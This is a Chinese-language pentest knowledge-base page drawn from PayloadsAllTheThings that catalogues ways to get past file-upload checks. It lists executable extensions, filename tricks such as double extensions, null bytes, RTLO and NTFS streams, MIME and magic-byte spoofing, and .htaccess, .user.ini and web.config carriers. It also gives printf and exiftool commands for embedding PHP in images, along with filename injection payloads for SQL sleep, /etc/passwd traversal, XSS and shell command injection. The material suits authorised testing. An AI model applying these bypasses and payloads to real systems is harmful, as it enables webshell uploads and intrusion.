derived_from: swisskyrepo/PayloadsAllTheThings@08ea40e77db3f42ef8f20c65196f3936a19b6c86
上游路径：`kb/upstream/patt/Upload Insecure Files/`（MIT）；摘编自 `README.md` 的 `Defaults Extensions`、`Upload Tricks`、`Filename Vulnerabilities`、`Picture Compression`、`Picture Metadata`、`Configuration Files` 各节。

# 上传绕过清单

按「换什么」组织，不按「哪个靶场」。每条都能单独施加，也都能组合；组合前先确认单条的效果，否则难以判断哪一层被突破。

## 可执行后缀全集

| 运行时 | 常用与少见后缀 |
|---|---|
| PHP | `.php` `.php3` `.php4` `.php5` `.php7` `.pht` `.phps` `.phar` `.phpt` `.pgif` `.phtml` `.phtm` `.inc` |
| ASP/.NET | `.asp` `.aspx` `.config` `.cer` `.asa` `.soap` `.asmx` `.ashx` `.ascx` |
| JSP | `.jsp` `.jspx` `.jsw` `.jsv` `.jspf` `.wss` `.do` `.actions` |
| Perl | `.pl` `.pm` `.cgi` `.lib` |
| ColdFusion | `.cfm` `.cfml` `.cfc` `.dbm` |
| Node.js | `.js` `.json` `.node` |

滥用型后缀（不执行代码也可能触发漏洞）：`.svg`（XXE/XSS/SSRF）、`.gif`（XSS）、`.csv`（公式注入）、`.xml`（XXE）、`.avi`（LFI/SSRF 载体）、`.html`（XSS/跳转）、`.zip`（解压链、RCE gadget）。

## 文件名校验绕过

```text
x.jpg.php            # 双扩展名，右端命中处理器
x.php.jpg            # 反向双扩展名，靠 Apache AddHandler 命中
x.pHp  x.PhAr        # 大小写
x.php%00.jpg         # 空字节，针对 pathinfo() 类实现
x.php\x00.png
x.php.               # 尾点，Windows 落盘时被去掉
x.php%20  x.php%0a   # 尾随空白/换行
x.php%0d%0a.jpg
x.jsp/./././.        # 多特殊字符
x.php/  x.php.\      # 斜杠变体
name.%E2%80%AEphp.jpg  # RTLO，显示为 name.gpj.jpg
filename*=UTF8''myfile%0a.txt   # RFC 5987 形式
```

Windows 侧还有一类「落盘时字符被改写」的技巧：`<` `>` `"` 等字符在保存时会被替换（例如 `web<<` → `web**`，可覆盖 `web.config`），尾点与尾空格被去掉。这类变形要靠响应里的实际文件名确认，不可凭构造推断。

## 传输层字段

| 手段 | 写法 | 说明 |
|---|---|---|
| Content-Type 伪造 | `type=image/gif`、`image/png`、`image/jpeg` | 只骗过 MIME 判断 |
| Content-Type 重复 | 同一 part 出现两次 `Content-Type` | 校验层与存储层取值不一致时有效 |
| 魔数前缀 | 文本前加 `GIF89a`、`\xff\xd8\xff`、`\x89PNG\r\n\x1a\n` | 对抗 `getimagesize`/`fileinfo` |
| 后缀与类型错配 | `.jpg` + `application/x-httpd-php` | 试探按哪一方判定 |
| multipart 边界混淆 | 多余的 `--boundary`、重复 `name` | 解析器差异 |

## NTFS 交替数据流

```text
x.asp:.jpg
x.asp::$DATA
x.asp::$data.
```

冒号后是流名，落盘后主文件名仍是 `x.asp`。仅在 Windows/IIS 上成立，且访问时是否解析取决于处理链。

## 配置文件载体

| 文件 | 目标栈 | 作用 |
|---|---|---|
| `.htaccess` | Apache + mod_php | `AddType`/`AddHandler` 改后缀映射；`php_value auto_prepend_file` 前置脚本 |
| `.user.ini` | PHP-FPM / CGI | `auto_prepend_file`，需 `user_ini.filename` 开启，有缓存延迟 |
| `web.config` | IIS/.NET | `handlers` 映射后缀到 ASP.NET 处理器 |
| `uwsgi.ini` | uWSGI | 指定 `module`/`py-entry`，可加载任意 Python |
| `__init__.py` | Python 包目录 | 被导入时执行，配合目录穿越写包路径 |

`.htaccess` 只影响自身目录及子目录，因此必须与目标可执行文件同目录；判定标准是「上传配置后，另一个受控后缀被解析」，而不是「配置文件上传成功」。

## 图片马

| 构造 | 命令 | 适用 |
|---|---|---|
| 尾附 | `printf '<?php echo "MARK"; ?>' >> probe.jpg` | 服务端原样存储 |
| EXIF 注入 | `exiftool -Comment='<?php echo "MARK"; ?>' probe.jpg` | 元数据未清洗 |
| 压缩存活 | GIF 全局色表、PNG `PLTE`、JPEG 注释段内嵌 | 二次渲染仍保留 |
| 尺寸/格式欺骗 | 真实小图 + 尾部载荷 | 通过 `getimagesize` 又保留内容 |

验证必须看服务端返回的对象（原图或缩略图）里标记是否还在：

```bash
curl -sS -o RESULT_DIR/up/back.jpg 'https://TARGET/uploads/PATH/x.jpg'
grep -c 'MARK' RESULT_DIR/up/back.jpg
```

## 文件名本身作为注入点

上传接口常把文件名拼进 SQL、日志、命令、页面，于是出现第二漏洞面：

```text
poc.js'(select*from(select(sleep(20)))a)+'.jpg
image.png../../../../../../../etc/passwd
'"><img src=x onerror=alert(document.domain)>.jpg
; sleep 10;.jpg
```

这类问题的判定靠对方系统的响应（延时、报错、路径穿越结果），不靠上传结果。

## 判定与记录

| 观察 | 记录字段 | 结论 |
|---|---|---|
| 上传 2xx 且有路径 | `landed_path` | 落地 |
| 访问返回原始字节 | `byte_check=equal` | 未被改写 |
| 响应含 marker 输出 | `executed=true` | 执行 |
| 响应含源码 | `source_leak=true` | 未执行，另记泄露 |
| 被拒且无残留 | `blocked_at=name/mime/magic` | 该维度有校验 |
| 被拒但仍可访问旧文件 | `residual=true` | 残留/覆盖问题 |

每个组合一行，字段与 `skills/file-upload-parser-chain/SKILL.md` 的 `matrix.json` 对齐。
